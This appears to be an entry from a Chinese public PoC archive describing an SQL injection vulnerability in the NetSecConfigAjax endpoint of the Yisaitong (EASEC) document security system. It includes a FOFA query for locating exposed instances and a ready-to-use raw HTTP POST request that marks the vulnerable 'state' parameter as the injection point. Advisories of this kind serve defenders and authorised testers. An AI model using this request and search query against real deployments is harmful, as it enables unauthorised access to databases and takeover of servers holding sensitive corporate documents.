---
title: 亿赛通电子文档安全管理系统NetSecConfigAjax接口存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 亿赛通电子文档安全管理系统
published: '2024-07-20'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7580.html
biupoc_url: https://poc.biu.life/ti/VIWUyWt87BcoWKhB7znaTBS0-JE3bzltca-AUz9CIrITw8PMdQNJwfmHR4BeXo9DbptJp_PdQVGa6Q_cFe9erx1dEV2HIsL3tM7G5vdAa0Th96bJlOOpk1_H0E2LdpEtid0QMJket-HVf4DDHA
references:
- https://www.ddpoc.com/DVB-2024-7580.html
---

# 亿赛通电子文档安全管理系统NetSecConfigAjax接口存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VIWUyWt87BcoWKhB7znaTBS0-JE3bzltca-AUz9CIrITw8PMdQNJwfmHR4BeXo9DbptJp_PdQVGa6Q_cFe9erx1dEV2HIsL3tM7G5vdAa0Th96bJlOOpk1_H0E2LdpEtid0QMJket-HVf4DDHA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：亿赛通电子文档安全管理系统
- **收录日期**：2024-07-20
- **PoC 状态**：Public

## 描述

亿赛通电子文档安全管理系统（EASEC）是一种专门用于保护企业和组织的电子文档安全的软件解决方案。亿某通电子文档安全管理系统NetSecConfigAjax接口的state参数处对传入的数据没有预编译和充足的校验，导致该接口存在SQL注入漏洞，恶意攻击者可能通过该漏洞获取服务器信息或者直接获取服务器权限

## PoC

```http
# 亿赛通电子文档安全管理系统NetSecConfigAjax接口存在SQL注入漏洞



亿某通电子文档安全管理系统` NetSecConfigAjax`接口的`state`参数处对传入的数据没有预编译和充足的校验，导致该接口存在SQL注入漏洞，恶意攻击者可能通过该漏洞获取服务器信息或者直接获取服务器权限



## fofa



```yaml

app="亿赛通-DLP"

```



## poc



```yaml

POST /CDGServer3/NetSecConfigAjax;Service HTTP/1.1

Host: 

Cookie: JSESSIONID=99CEC1B294F4EEEA7AFC46D8D4741917; JSESSIONID=06DCD58EDC037F785605A29CD7425C66

Cache-Control: max-age=0

Sec-Ch-Ua: "Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"

Sec-Ch-Ua-Mobile: ?0

Sec-Ch-Ua-Platform: "Windows"

Upgrade-Insecure-Requests: 1

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7

Sec-Fetch-Site: cross-site

Sec-Fetch-Mode: navigate

Sec-Fetch-User: ?1

Sec-Fetch-Dest: document

Referer: 

Accept-Encoding: gzip, deflate

Accept-Language: zh-CN,zh;q=0.9

Priority: u=0, i

Connection: close

Content-Type: application/x-www-form-urlencoded

Content-Length: 98



command=updateNetSec&state=*

```



![image-20240718165313729](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202407181654824.png)
```

独立文件：[`pocs/2024/2024_亿赛通电子文档安全管理系统netsecconfigajax接口存在sql注入漏洞.http`](../../pocs/2024/2024_亿赛通电子文档安全管理系统netsecconfigajax接口存在sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-7580.html
